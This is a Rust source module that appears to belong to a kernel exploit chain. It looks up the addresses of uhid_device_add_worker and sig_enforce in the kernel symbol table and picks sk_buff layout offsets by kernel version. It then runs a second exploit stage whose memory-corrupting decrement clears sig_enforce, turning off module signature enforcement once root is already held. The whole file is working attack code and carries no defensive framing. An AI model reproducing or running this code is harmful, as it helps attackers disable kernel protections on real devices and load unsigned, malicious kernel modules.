//! sig_enforce readback primitive derived ONLY from the live kernel symbol table.
//!
//! No chain profile is read.  The only kernel data needed by the decrement write is
//! the link-time addresses of `uhid_device_add_worker` and `sig_enforce` from the
//! full symbol table.  chain2 adds the leaked slide exactly once.  The write is
//! skb_shared_info.dataref-- (a 32-bit decrement): bool 1 becomes 0 without
//! carrying into the upper 24 bits and without touching the following symbol.
//! The structural offsets are the two UHID layouts shared by the supported KMIs.

use crate::profile::{self, Profile};

fn lookup(path: &str, want: &str) -> Option<u64> {
    let text = std::fs::read_to_string(path).ok()?;
    for line in text.lines() {
        let p: Vec<&str> = line.split_whitespace().collect();
        let (name, addr) = if p.len() >= 3 {
            (p[2], p[0]) // /proc/kallsyms: addr type name
        } else if p.len() == 2 {
            (p[0], p[1]) // ek-g<token>.ksyms: name 0xaddr
        } else {
            continue;
        };
        if name != want {
            continue;
        }
        let a = u64::from_str_radix(addr.trim_start_matches("0x"), 16).ok()?;
        if a != 0 {
            return Some(a);
        }
    }
    None
}

/// `EK-53361 sigclear --syms FULL [--target 0xLINK]`
/// Both addresses are link-time addresses from the full table (the optional
/// target override is also a link-time address).  The chain script calls this
/// only after its uid=0/permissive window is proven.
pub fn run(args: &[String]) {
    let mut syms: Option<String> = None;
    let mut target: Option<u64> = None;
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "--syms" if i + 1 < args.len() => {
                syms = Some(args[i + 1].clone());
                i += 2;
            }
            "--target" if i + 1 < args.len() => {
                let raw = args[i + 1].trim_start_matches("0x");
                target = u64::from_str_radix(raw, 16).ok();
                i += 2;
            }
            _ => {
                eprintln!("[sigclear] bad argument: {}", args[i]);
                std::process::exit(2);
            }
        }
    }
    let Some(syms) = syms else {
        println!("SIGCLEAR_ENGINE=no_symbols");
        std::process::exit(2);
    };
    let worker = match lookup(&syms, "uhid_device_add_worker") {
        Some(a) => a,
        None => {
            println!("SIGCLEAR_ENGINE=no_worker");
            std::process::exit(3);
        }
    };
    let target = match target.or_else(|| lookup(&syms, "sig_enforce")) {
        Some(a) => a,
        None => {
            println!("SIGCLEAR_ENGINE=no_target");
            std::process::exit(4);
        }
    };

    let mut p = Profile::g142();
    p.worker_cfi_link = worker;
    p.worker_cfi_link_alt = 0;
    p.sig_enforce_link = target;
    p.target_link = target;
    // 6.6 uses the smaller sk_buff layout; all other profiled KMIs use g142's.
    let release = std::fs::read_to_string("/proc/version").unwrap_or_default();
    let is_66 = release.contains(" 6.6.") || release.contains(" 6.6-");
    if is_66 {
        p.skb_data_off = 0xd8;
        p.skb_head_off = 0xd0;
        p.skb_users_off = 0xe4;
    }
    profile::set(p);
    println!(
        "[sigclear] source=symbols worker=0x{worker:x} target=0x{target:x} layout={}",
        if is_66 { "6.6" } else { "62" }
    );
    let argv: Vec<String> = [
        "--target", &format!("0x{target:x}"),
        "--attempts", "200", "--gate", "0", "--safegate", "1",
    ].iter().map(|s| s.to_string()).collect();
    crate::chain::chain2(&argv);
}
